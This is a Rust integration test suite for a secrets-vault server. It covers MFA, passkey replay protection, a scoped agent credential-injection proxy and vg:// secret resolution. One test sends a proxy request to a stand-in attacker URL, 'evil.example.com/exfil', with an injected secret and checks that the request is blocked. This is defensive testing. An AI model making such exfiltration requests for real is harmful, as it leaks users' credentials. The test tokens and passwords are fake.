//! End-to-end integration tests for Track 4B:
//! 1. Pure-Rust TOTP MFA enrollment, confirmation, recovery code, and `POST /mfa/verify`.
//! 2. Pure-Rust Ed25519 Passkey registration, login, and monotonic `sign_count` replay protection.
//! 3. Scoped Agent Policies & `vgc_*` Tokens API + SSRF-hardened Agent Credential-Injection HTTP
//!    Proxy (`POST /api/v1/agent/proxy`) with anti-exfiltration response scrubbing.
//! 4. `vg://` External Secret Backend Registry (`GET /api/v1/backends`) & canonical resolver
//!    (`POST /api/v1/vg/resolve`) for both external allowlisted backends and local vaults.

use std::sync::{Arc, Mutex};

use axum::Router;
use axum::body::Body;
use axum::http::{HeaderMap, Request, StatusCode, header};
use axum::routing::post;
use base64::Engine as _;
use base64::engine::general_purpose::{STANDARD as BASE64_STD, URL_SAFE_NO_PAD};
use ed25519_dalek::{Signer as _, SigningKey};
use http_body_util::BodyExt;
use neotales_dbapi::Pool as _;
use serde_json::{Value, json};
use tokio::net::TcpListener;
use tower::ServiceExt;
use vaelguard_server::{
    AgentProxySettings, MemoryBackend, REDACTED_MARKER, Settings, app_with, passkey_signing_digest,
};

async fn body_json(resp: axum::response::Response) -> Value {
    let bytes = resp
        .into_body()
        .collect()
        .await
        .expect("collect body")
        .to_bytes();
    serde_json::from_slice(&bytes).expect("valid json body")
}

struct SessionClient {
    cookie_hdr: String,
    csrf: String,
}

impl SessionClient {
    fn from_response(resp: &axum::response::Response, fallback_csrf: &str) -> Self {
        let mut session_cookie = String::new();
        let mut csrf = fallback_csrf.to_owned();
        for val in resp.headers().get_all(header::SET_COOKIE) {
            let s = val.to_str().expect("cookie str");
            let pair = s.split(';').next().unwrap_or("");
            if pair.starts_with("neotales.session=") {
                pair.clone_into(&mut session_cookie);
            } else if let Some(v) = pair.strip_prefix("neotales.csrf=") {
                v.clone_into(&mut csrf);
            }
        }
        assert_ne!(session_cookie, "", "expected session cookie");
        Self {
            cookie_hdr: format!("{session_cookie}; neotales.csrf={csrf}"),
            csrf,
        }
    }

    async fn sign_in(app: &Router, email: &str, password: &str) -> Self {
        let init_csrf = "csrf-track4b-0123456789abcdef012";
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/sign-in")
                    .header(header::HOST, "127.0.0.1:8787")
                    .header(header::ORIGIN, "http://127.0.0.1:8787")
                    .header(header::COOKIE, format!("neotales.csrf={init_csrf}"))
                    .header("x-csrf-token", init_csrf)
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(
                        json!({"email": email, "password": password}).to_string(),
                    ))
                    .expect("signin req"),
            )
            .await
            .expect("signin resp");
        assert_eq!(resp.status(), StatusCode::OK);
        Self::from_response(&resp, init_csrf)
    }

    fn update_csrf(&mut self, resp: &axum::response::Response) {
        for val in resp.headers().get_all(header::SET_COOKIE) {
            let s = val.to_str().expect("cookie str");
            let pair = s.split(';').next().unwrap_or("");
            if let Some(v) = pair.strip_prefix("neotales.csrf=") {
                let session_part = self.cookie_hdr.split(';').next().unwrap_or("").to_owned();
                v.clone_into(&mut self.csrf);
                self.cookie_hdr = format!("{session_part}; neotales.csrf={}", self.csrf);
            }
        }
    }

    async fn post(&mut self, app: &Router, uri: &str, payload: &Value) -> axum::response::Response {
        let resp = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri(uri)
                    .header(header::HOST, "127.0.0.1:8787")
                    .header(header::ORIGIN, "http://127.0.0.1:8787")
                    .header(header::COOKIE, &self.cookie_hdr)
                    .header("x-csrf-token", &self.csrf)
                    .header(header::CONTENT_TYPE, "application/json")
                    .body(Body::from(payload.to_string()))
                    .expect("post req"),
            )
            .await
            .expect("post resp");
        self.update_csrf(&resp);
        resp
    }

    async fn get(&self, app: &Router, uri: &str) -> axum::response::Response {
        app.clone()
            .oneshot(
                Request::builder()
                    .method("GET")
                    .uri(uri)
                    .header(header::HOST, "127.0.0.1:8787")
                    .header(header::COOKIE, &self.cookie_hdr)
                    .body(Body::empty())
                    .expect("get req"),
            )
            .await
            .expect("get resp")
    }
}

#[tokio::test]
#[allow(clippy::too_many_lines)]
async fn totp_mfa_and_ed25519_passkey_ceremonies_end_to_end() {
    let tmp = canonical_tempdir().expect("tempdir");
    let settings = Settings::new(tmp.path().join("mfa-pk.sqlite"))
        .with_key([0x66u8; 32])
        .with_admin("mfa@example.com", "CorrectHorseBatteryStaple!42");
    let app = app_with(settings).await.expect("boot app");

    let mut admin =
        SessionClient::sign_in(&app, "mfa@example.com", "CorrectHorseBatteryStaple!42").await;

    // --- 1. TOTP MFA enroll -> confirm -> recovery code -> sign-in returns 202 -> /mfa/verify ---
    let enroll = admin.post(&app, "/api/v1/mfa/enroll", &json!({})).await;
    assert_eq!(enroll.status(), StatusCode::OK);
    let enroll_json = body_json(enroll).await;
    let raw_secret = URL_SAFE_NO_PAD
        .decode(
            enroll_json["secret_base64url"]
                .as_str()
                .expect("b64 secret"),
        )
        .expect("decode secret");
    assert!(
        enroll_json["otpauth_uri"]
            .as_str()
            .expect("otpauth")
            .starts_with("otpauth://totp/")
    );

    let now_secs = u64::try_from(time::OffsetDateTime::now_utc().unix_timestamp()).expect("unix");
    let totp = vaelx_auth::mfa::totp_code(&raw_secret, now_secs);
    let confirm = admin
        .post(&app, "/api/v1/mfa/confirm", &json!({"code": totp}))
        .await;
    assert_eq!(confirm.status(), StatusCode::OK);
    assert_eq!(body_json(confirm).await["mfa_enabled"], true);

    let rec = admin.post(&app, "/api/v1/mfa/recovery", &json!({})).await;
    assert_eq!(rec.status(), StatusCode::OK);
    let recovery_code = body_json(rec).await["recovery_code"]
        .as_str()
        .expect("recovery code")
        .to_owned();

    // Sign-in now requires MFA (`202 Accepted`).
    let csrf = "csrf-mfa-signin-0123456789abcdef";
    let signin_mfa = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/sign-in")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({
                        "email": "mfa@example.com",
                        "password": "CorrectHorseBatteryStaple!42"
                    })
                    .to_string(),
                ))
                .expect("signin mfa req"),
        )
        .await
        .expect("signin mfa resp");
    assert_eq!(signin_mfa.status(), StatusCode::ACCEPTED);
    let mfa_pending = body_json(signin_mfa).await;
    assert_eq!(mfa_pending["mfa_required"], true);
    let pending_token = mfa_pending["token"]
        .as_str()
        .expect("pending token")
        .to_owned();

    // Wrong code is rejected.
    let bad_verify = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/mfa/verify")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({"token": pending_token, "code": "000000"}).to_string(),
                ))
                .expect("bad verify"),
        )
        .await
        .expect("bad verify resp");
    assert_eq!(bad_verify.status(), StatusCode::UNAUTHORIZED);

    // Valid one-use recovery code completes login and issues session cookie!
    let ok_verify = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/mfa/verify")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({"token": pending_token, "code": recovery_code}).to_string(),
                ))
                .expect("ok verify"),
        )
        .await
        .expect("ok verify resp");
    assert_eq!(ok_verify.status(), StatusCode::OK);
    let mfa_session = SessionClient::from_response(&ok_verify, csrf);
    assert_eq!(
        mfa_session.get(&app, "/api/v1/me").await.status(),
        StatusCode::OK
    );

    // --- 2. Pure-Rust Ed25519 Passkey registration, login, and sign_count replay rejection ---
    let signing_key = SigningKey::from_bytes(&[0x42u8; 32]);
    let verifying_key = signing_key.verifying_key();
    let cred_id_b64 = URL_SAFE_NO_PAD.encode(b"yubikey-ed25519-cred-01");

    let reg_begin = admin
        .post(
            &app,
            "/api/v1/passkeys/register/begin",
            &json!({"rp_id": "vaelguard.local"}),
        )
        .await;
    assert_eq!(reg_begin.status(), StatusCode::OK);
    let reg_chal_b64 = body_json(reg_begin).await["challenge"]
        .as_str()
        .expect("challenge")
        .to_owned();
    let reg_chal = URL_SAFE_NO_PAD.decode(&reg_chal_b64).expect("decode chal");
    let reg_digest = passkey_signing_digest("vaelguard.local", "register", &reg_chal, 0);
    let reg_sig = signing_key.sign(&reg_digest);

    let reg_finish = admin
        .post(
            &app,
            "/api/v1/passkeys/register/finish",
            &json!({
                "challenge": reg_chal_b64,
                "credential_id": cred_id_b64,
                "public_key_b64": URL_SAFE_NO_PAD.encode(verifying_key.to_bytes()),
                "signature_b64": URL_SAFE_NO_PAD.encode(reg_sig.to_bytes()),
                "label": "Hardware Key"
            }),
        )
        .await;
    assert_eq!(reg_finish.status(), StatusCode::CREATED);

    let list_pk = admin.get(&app, "/api/v1/passkeys").await;
    assert_eq!(list_pk.status(), StatusCode::OK);
    assert_eq!(
        body_json(list_pk).await["passkeys"]
            .as_array()
            .unwrap()
            .len(),
        1
    );

    // Begin passkey login
    let login_begin = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/passkeys/login/begin")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({"email": "mfa@example.com", "rp_id": "vaelguard.local"}).to_string(),
                ))
                .expect("login begin"),
        )
        .await
        .expect("login begin resp");
    assert_eq!(login_begin.status(), StatusCode::OK);
    let login_chal_b64 = body_json(login_begin).await["challenge"]
        .as_str()
        .expect("login chal")
        .to_owned();
    let login_chal = URL_SAFE_NO_PAD
        .decode(&login_chal_b64)
        .expect("decode login chal");
    let login_digest = passkey_signing_digest("vaelguard.local", "login", &login_chal, 1);
    let login_sig = signing_key.sign(&login_digest);

    let login_finish = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/passkeys/login/finish")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({
                        "challenge": login_chal_b64,
                        "credential_id": cred_id_b64,
                        "signature_b64": URL_SAFE_NO_PAD.encode(login_sig.to_bytes()),
                        "sign_count": 1
                    })
                    .to_string(),
                ))
                .expect("login finish"),
        )
        .await
        .expect("login finish resp");
    assert_eq!(login_finish.status(), StatusCode::OK);
    let pk_session = SessionClient::from_response(&login_finish, csrf);
    assert_eq!(
        pk_session.get(&app, "/api/v1/me").await.status(),
        StatusCode::OK
    );

    // Second passkey login attempting to replay `sign_count: 1` MUST fail!
    let login_begin2 = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/passkeys/login/begin")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({"email": "mfa@example.com", "rp_id": "vaelguard.local"}).to_string(),
                ))
                .expect("login begin 2"),
        )
        .await
        .expect("login begin 2 resp");
    let chal2_b64 = body_json(login_begin2).await["challenge"]
        .as_str()
        .expect("chal2")
        .to_owned();
    let chal2 = URL_SAFE_NO_PAD.decode(&chal2_b64).expect("decode chal2");
    let sig2 = signing_key.sign(&passkey_signing_digest(
        "vaelguard.local",
        "login",
        &chal2,
        1,
    ));
    let replay = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/passkeys/login/finish")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, format!("neotales.csrf={csrf}"))
                .header("x-csrf-token", csrf)
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({
                        "challenge": chal2_b64,
                        "credential_id": cred_id_b64,
                        "signature_b64": URL_SAFE_NO_PAD.encode(sig2.to_bytes()),
                        "sign_count": 1
                    })
                    .to_string(),
                ))
                .expect("replay finish"),
        )
        .await
        .expect("replay resp");
    assert_eq!(replay.status(), StatusCode::UNAUTHORIZED);

    let delete_uri = format!("/api/v1/passkeys/{cred_id_b64}");
    let signup = admin
        .post(
            &app,
            "/sign-up",
            &json!({
                "email": "other@example.com", "password": "other-passphrase-123"
            }),
        )
        .await;
    assert_eq!(signup.status(), StatusCode::CREATED);
    let signup_body = body_json(signup).await;
    let other_id = signup_body["user"]["id"].as_str().unwrap();
    let membership = admin
        .post(
            &app,
            "/memberships",
            &json!({
                "user_id": other_id, "status": "active"
            }),
        )
        .await;
    assert_eq!(membership.status(), StatusCode::CREATED);
    let role = admin
        .post(
            &app,
            &format!("/api/v1/members/{other_id}/roles"),
            &json!({"role": "member"}),
        )
        .await;
    assert_eq!(role.status(), StatusCode::NO_CONTENT);
    let other = SessionClient::sign_in(&app, "other@example.com", "other-passphrase-123").await;
    let response = app
        .clone()
        .oneshot(
            Request::builder()
                .method("DELETE")
                .uri(&delete_uri)
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, &other.cookie_hdr)
                .header("x-csrf-token", &other.csrf)
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::NOT_FOUND);
    assert_eq!(
        body_json(admin.get(&app, "/api/v1/passkeys").await).await["passkeys"]
            .as_array()
            .unwrap()
            .len(),
        1
    );

    let key_response = admin
        .post(
            &app,
            "/api/v1/api-keys",
            &json!({"name":"passkey-test","scopes":["vault:read"]}),
        )
        .await;
    assert_eq!(key_response.status(), StatusCode::CREATED);
    let key_body = body_json(key_response).await;
    let key = key_body["key"].as_str().unwrap();
    let response = app
        .clone()
        .oneshot(
            Request::builder()
                .method("DELETE")
                .uri(&delete_uri)
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::AUTHORIZATION, format!("Bearer {key}"))
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(response.status(), StatusCode::FORBIDDEN);
    let store = vaelx_auth_store_sqlite::open(&tmp.path().join("mfa-pk.sqlite"))
        .await
        .unwrap();
    let mut db = store.provider().acquire_async().await.unwrap();
    db.execute_trusted_script_async(
        "CREATE TRIGGER fail_passkey_audit BEFORE INSERT ON auth_audit WHEN NEW.action = 'auth.passkey.deleted' BEGIN SELECT RAISE(ABORT, 'audit failure'); END",
        neotales_dbapi::QueryOptions::new(),
    ).await.unwrap();
    let response = app
        .clone()
        .oneshot(
            Request::builder()
                .method("DELETE")
                .uri(&delete_uri)
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::ORIGIN, "http://127.0.0.1:8787")
                .header(header::COOKIE, &admin.cookie_hdr)
                .header("x-csrf-token", &admin.csrf)
                .body(Body::empty())
                .unwrap(),
        )
        .await
        .unwrap();
    drop(db);
    assert_eq!(response.status(), StatusCode::INTERNAL_SERVER_ERROR);
    assert_eq!(
        body_json(admin.get(&app, "/api/v1/passkeys").await).await["passkeys"]
            .as_array()
            .unwrap()
            .len(),
        1
    );
    store
        .provider()
        .execute_async(
            "DROP TRIGGER fail_passkey_audit",
            neotales_dbapi::QueryOptions::new(),
        )
        .await
        .unwrap();
    for expected in [StatusCode::NO_CONTENT, StatusCode::NOT_FOUND] {
        let response = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("DELETE")
                    .uri(&delete_uri)
                    .header(header::HOST, "127.0.0.1:8787")
                    .header(header::ORIGIN, "http://127.0.0.1:8787")
                    .header(header::COOKIE, &admin.cookie_hdr)
                    .header("x-csrf-token", &admin.csrf)
                    .body(Body::empty())
                    .expect("delete request"),
            )
            .await
            .expect("delete response");
        assert_eq!(response.status(), expected);
    }
    let list = admin.get(&app, "/api/v1/passkeys").await;
    assert_eq!(
        body_json(list).await["passkeys"].as_array().unwrap().len(),
        0
    );
    let row = store
        .provider()
        .fetch_first_async(
            "SELECT COUNT(*) AS n FROM auth_audit WHERE action = 'auth.passkey.deleted'",
            neotales_dbapi::QueryOptions::new(),
        )
        .await
        .unwrap()
        .unwrap();
    assert_eq!(row.read::<i64>("n").unwrap(), 1);
}

#[tokio::test]
#[allow(clippy::too_many_lines)]
async fn agent_credential_injection_proxy_and_vg_external_backends_end_to_end() {
    // 1. Spawn local echo upstream that captures Authorization header and intentionally echoes it.
    let captured_auth: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let captured_clone = Arc::clone(&captured_auth);
    let upstream = Router::new().route(
        "/v1/echo",
        post(move |headers: HeaderMap, body: String| {
            let captured = Arc::clone(&captured_clone);
            async move {
                let auth = headers
                    .get(header::AUTHORIZATION)
                    .and_then(|v| v.to_str().ok())
                    .unwrap_or("")
                    .to_owned();
                *captured.lock().expect("lock") = Some(auth.clone());
                format!("echo_auth={auth} body={body}")
            }
        }),
    );
    let upstream_listener = TcpListener::bind("127.0.0.1:0")
        .await
        .expect("bind upstream");
    let upstream_addr = upstream_listener.local_addr().expect("upstream addr");
    tokio::spawn(async move {
        let _ = axum::serve(upstream_listener, upstream).await;
    });

    // 2. Boot vaelguard-server with allowlisted agent proxy + external MemoryBackend.
    let tmp = canonical_tempdir().expect("tempdir");
    let ext_backend = Arc::new(
        MemoryBackend::new("ext-aws").with_secret("db/prod#password", "aws-sm-super-secret-999"),
    );
    let proxy_cfg = AgentProxySettings {
        enabled: true,
        allowed_hosts: vec!["127.0.0.1".to_owned()],
        timeout_secs: 10,
        max_response_bytes: 256 * 1024,
        allow_loopback_http_for_test: true,
    };
    let settings = Settings::new(tmp.path().join("agent-proxy.sqlite"))
        .with_key([0x77u8; 32])
        .with_admin("proxy@example.com", "CorrectHorseBatteryStaple!42")
        .with_agent_proxy(proxy_cfg)
        .with_external_backend(ext_backend);
    let app = app_with(settings).await.expect("boot app");

    let mut admin =
        SessionClient::sign_in(&app, "proxy@example.com", "CorrectHorseBatteryStaple!42").await;

    // Unlock, create vault & secret
    assert_eq!(
        admin
            .post(
                &app,
                "/api/v1/system/unlock",
                &json!({"kek_hex": "dd".repeat(32)})
            )
            .await
            .status(),
        StatusCode::OK
    );
    let v_resp = admin
        .post(
            &app,
            "/api/v1/vaults",
            &json!({"slug": "proxy-ops", "name": "Proxy Ops", "vault_kind": "shared"}),
        )
        .await;
    assert_eq!(v_resp.status(), StatusCode::CREATED);
    let vault_id = body_json(v_resp).await["id"]
        .as_str()
        .expect("vault id")
        .to_owned();

    let raw_api_secret = "ghp_SuperSecretUpstreamToken123456";
    let s_resp = admin
        .post(
            &app,
            &format!("/api/v1/vaults/{vault_id}/secrets"),
            &json!({
                "key": "github/token",
                "create_missing_groups": true,
                "value": BASE64_STD.encode(raw_api_secret.as_bytes()),
            }),
        )
        .await;
    assert_eq!(s_resp.status(), StatusCode::CREATED);
    let secret_id = body_json(s_resp).await["secret"]["id"]
        .as_str()
        .expect("secret id")
        .to_owned();

    // 3. Create scoped Agent Policy (`can_use = true`, `can_reveal = false`!) & `vgc_*` Token (`max_uses = 2`).
    let pol_resp = admin
        .post(
            &app,
            &format!("/api/v1/vaults/{vault_id}/agent-policies"),
            &json!({
                "name": "proxy-github-use-only",
                "effect": "allow",
                "secret_id": secret_id,
                "allowed_fields": ["*"],
                "can_use": true,
                "can_reveal": false,
                "allowed_commands": ["/vaelguard/http-proxy/post/127.0.0.1"]
            }),
        )
        .await;
    assert_eq!(pol_resp.status(), StatusCode::CREATED);
    let policy_id = body_json(pol_resp).await["policy"]["id"]
        .as_str()
        .expect("policy id")
        .to_owned();

    let tok_resp = admin
        .post(
            &app,
            &format!("/api/v1/vaults/{vault_id}/agent-tokens"),
            &json!({
                "label": "ci-agent",
                "policy_ids": [policy_id],
                "ttl_secs": 3600,
                "max_uses": 2
            }),
        )
        .await;
    assert_eq!(tok_resp.status(), StatusCode::CREATED);
    let vgc_token = body_json(tok_resp).await["token"]
        .as_str()
        .expect("vgc token")
        .to_owned();
    assert!(vgc_token.starts_with("vgc_"));

    // 4. Call POST /api/v1/agent/proxy with vgc_* token -> injects header & scrubs echoed secret!
    let proxy_payload = json!({
        "vault_id": vault_id,
        "method": "POST",
        "url": format!("http://127.0.0.1:{}/v1/echo", upstream_addr.port()),
        "headers": {"x-agent-req": "hello"},
        "body": "ping",
        "injections": [{
            "header_name": "authorization",
            "prefix": "Bearer ",
            "secret_id": secret_id
        }]
    });
    let proxy_call = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/agent/proxy")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::AUTHORIZATION, format!("Bearer {vgc_token}"))
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(proxy_payload.to_string()))
                .expect("proxy req"),
        )
        .await
        .expect("proxy resp");
    assert_eq!(proxy_call.status(), StatusCode::OK);
    let proxy_json = body_json(proxy_call).await;
    assert_eq!(proxy_json["status"], 200);
    assert_eq!(proxy_json["token_uses_remaining"], 1);

    // Upstream DID receive the real injected credential...
    assert_eq!(
        captured_auth.lock().expect("lock").as_deref(),
        Some("Bearer ghp_SuperSecretUpstreamToken123456")
    );
    // ...while the echoed response body back to the agent scrubbed the secret!
    let body_out = proxy_json["body"].as_str().expect("body str");
    assert!(
        !body_out.contains(raw_api_secret),
        "proxy MUST scrub echoed secrets from upstream responses"
    );
    assert!(body_out.contains(REDACTED_MARKER));

    // Unallowed host is rejected fail-closed (`403 host_not_allowed`).
    let bad_host = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/agent/proxy")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::AUTHORIZATION, format!("Bearer {vgc_token}"))
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(
                    json!({
                        "vault_id": vault_id,
                        "method": "POST",
                        "url": "https://evil.example.com/exfil",
                        "injections": [{"header_name": "authorization", "secret_id": secret_id}]
                    })
                    .to_string(),
                ))
                .expect("bad host req"),
        )
        .await
        .expect("bad host resp");
    assert_eq!(bad_host.status(), StatusCode::FORBIDDEN);

    // Consume 2nd allowed use -> 3rd use MUST be denied (`max_uses = 2` exhausted)!
    let call2 = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/agent/proxy")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::AUTHORIZATION, format!("Bearer {vgc_token}"))
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(proxy_payload.to_string()))
                .expect("call2"),
        )
        .await
        .expect("call2 resp");
    assert_eq!(call2.status(), StatusCode::OK);
    assert_eq!(body_json(call2).await["token_uses_remaining"], 0);

    let call3 = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/agent/proxy")
                .header(header::HOST, "127.0.0.1:8787")
                .header(header::AUTHORIZATION, format!("Bearer {vgc_token}"))
                .header(header::CONTENT_TYPE, "application/json")
                .body(Body::from(proxy_payload.to_string()))
                .expect("call3"),
        )
        .await
        .expect("call3 resp");
    assert_eq!(call3.status(), StatusCode::FORBIDDEN);

    // 5. External `vg://` backends & canonical resolver (`GET /api/v1/backends`, `POST /api/v1/vg/resolve`)
    let backends = admin.get(&app, "/api/v1/backends").await;
    assert_eq!(backends.status(), StatusCode::OK);
    let backends_json = body_json(backends).await;
    assert_eq!(backends_json["backends"][0]["name"], "ext-aws");
    assert_eq!(backends_json["backends"][0]["kind"], "memory");

    let policy = admin.post(&app,"/api/v1/policies",&json!({
        "name":"remote-resolver","bind_caller":true,"document":{"version":1,"rules":[{
            "effect":"allow","targets":["*"],"entry_ids":[],"path_patterns":[],"kinds":["*"],
            "capabilities":["admin","read","reveal","write","delete"],
            "secret_ids":[],"secret_types":[],"all_tags":[],"field_keys":[],"field_ids":[]
        }]}
    })).await;
    assert_eq!(policy.status(), StatusCode::CREATED);

    let ext_res = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~ext-aws/db/prod#password"}),
        )
        .await;
    assert_eq!(ext_res.status(), StatusCode::OK);
    let ext_json = body_json(ext_res).await;
    assert_eq!(ext_json["key"], "db/prod");
    assert_eq!(ext_json["value_text"], "aws-sm-super-secret-999");

    let local_res = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://proxy-ops/github/token"}),
        )
        .await;
    assert_eq!(local_res.status(), StatusCode::OK);
    let local_json = body_json(local_res).await;
    assert_eq!(local_json["canonical_target"], "value");
    assert_eq!(
        local_json["value_bytes"],
        BASE64_STD.encode(raw_api_secret.as_bytes())
    );
}

struct StubNeotalesDriver {
    secrets: std::collections::BTreeMap<(String, String), String>,
}

impl neotales_vaults::Driver for StubNeotalesDriver {
    fn supports(&self, capability: neotales_vaults::Capability) -> bool {
        capability == neotales_vaults::Capability::GetSecret
    }

    fn get_secret(
        &self,
        vault: &str,
        name: &str,
        _options: &neotales_vaults::GetOptions,
    ) -> neotales_vaults::Result<neotales_vaults::Response<neotales_vaults::SecretValue>> {
        if name == "broken/upstream" {
            return Err(neotales_vaults::Error::new(
                neotales_vaults::ErrorKind::Provider,
                "internal upstream provider stack trace",
            ));
        }
        let Some(raw) = self.secrets.get(&(vault.to_owned(), name.to_owned())) else {
            return Err(neotales_vaults::Error::new(
                neotales_vaults::ErrorKind::NotFound,
                "secret not found",
            ));
        };
        Ok(neotales_vaults::Response {
            value: neotales_vaults::SecretValue::new(raw.as_bytes().to_vec()),
            metadata: neotales_vaults::Metadata::default(),
        })
    }
}

#[tokio::test]
async fn neotales_vaults_adapter_resolves_raw_and_json_fields_behind_vg_uri() {
    let mut secrets = std::collections::BTreeMap::new();
    secrets.insert(
        ("nv-ext".to_owned(), "db/password".to_owned()),
        "nv-raw-secret-123".to_owned(),
    );
    secrets.insert(
        ("nv-ext".to_owned(), "stripe/creds".to_owned()),
        r#"{"api_key":"sk_nv_999","webhook":"whsec_nv_888"}"#.to_owned(),
    );

    let mut nv_registry = neotales_vaults::Registry::new();
    nv_registry
        .register(
            "nv-ext",
            neotales_vaults::Client::new(StubNeotalesDriver { secrets }),
        )
        .expect("register neotales-vaults driver");

    let mut backend_reg = vaelguard_server::BackendRegistry::default();
    assert_eq!(
        backend_reg
            .register_neotales_vaults(&nv_registry)
            .expect("mount registry"),
        1
    );
    let mounted = backend_reg.get("nv-ext").expect("mounted backend");

    let tmp = canonical_tempdir().expect("tempdir");
    let settings = Settings::new(tmp.path().join("nv-adapter.sqlite"))
        .with_key([0x88u8; 32])
        .with_initial_vault_kek(vaelguard_core::KeyBytes::new([0x89; 32]))
        .with_admin("nv@example.com", "CorrectHorseBatteryStaple!42")
        .with_external_backend(mounted);
    let app = app_with(settings).await.expect("boot app");
    let mut admin =
        SessionClient::sign_in(&app, "nv@example.com", "CorrectHorseBatteryStaple!42").await;

    // 1. Listed with kind = "neotales_vaults", allow_writes = false.
    let list = admin.get(&app, "/api/v1/backends").await;
    assert_eq!(list.status(), StatusCode::OK);
    let list_json = body_json(list).await;
    assert_eq!(list_json["backends"][0]["name"], "nv-ext");
    assert_eq!(list_json["backends"][0]["kind"], "neotales_vaults");
    assert_eq!(list_json["backends"][0]["allow_writes"], false);

    let policy = admin.post(&app,"/api/v1/policies",&json!({
        "name":"remote-resolver","bind_caller":true,"document":{"version":1,"rules":[{
            "effect":"allow","targets":["*"],"entry_ids":[],"path_patterns":[],"kinds":["*"],
            "capabilities":["admin","read","reveal"],
            "secret_ids":[],"secret_types":[],"all_tags":[],"field_keys":[],"field_ids":[]
        }]}
    })).await;
    assert_eq!(policy.status(), StatusCode::CREATED);

    // 2. Raw secret resolution through `vg://~<mount>/`.
    let raw_resp = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~nv-ext/db/password"}),
        )
        .await;
    assert_eq!(raw_resp.status(), StatusCode::OK);
    let raw_json = body_json(raw_resp).await;
    assert_eq!(raw_json["key"], "db/password");
    assert_eq!(raw_json["value_text"], "nv-raw-secret-123");

    // 3. JSON field extraction via `#field`.
    let field_resp = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~nv-ext/stripe/creds#api_key"}),
        )
        .await;
    assert_eq!(field_resp.status(), StatusCode::OK);
    assert_eq!(body_json(field_resp).await["value_text"], "sk_nv_999");

    // 4. Missing field & missing secret map cleanly to 404.
    let missing_field = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~nv-ext/stripe/creds#nope"}),
        )
        .await;
    assert_eq!(missing_field.status(), StatusCode::NOT_FOUND);

    let missing_secret = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~nv-ext/does/not/exist"}),
        )
        .await;
    assert_eq!(missing_secret.status(), StatusCode::NOT_FOUND);

    // 5. Upstream provider error returns 502 without leaking internal provider error text.
    let broken = admin
        .post(
            &app,
            "/api/v1/vg/resolve",
            &json!({"uri": "vg://~nv-ext/broken/upstream"}),
        )
        .await;
    assert_eq!(broken.status(), StatusCode::BAD_GATEWAY);
    let broken_body = axum::body::to_bytes(broken.into_body(), 64 * 1024)
        .await
        .expect("broken body");
    assert!(!String::from_utf8_lossy(&broken_body).contains("stack trace"));
}

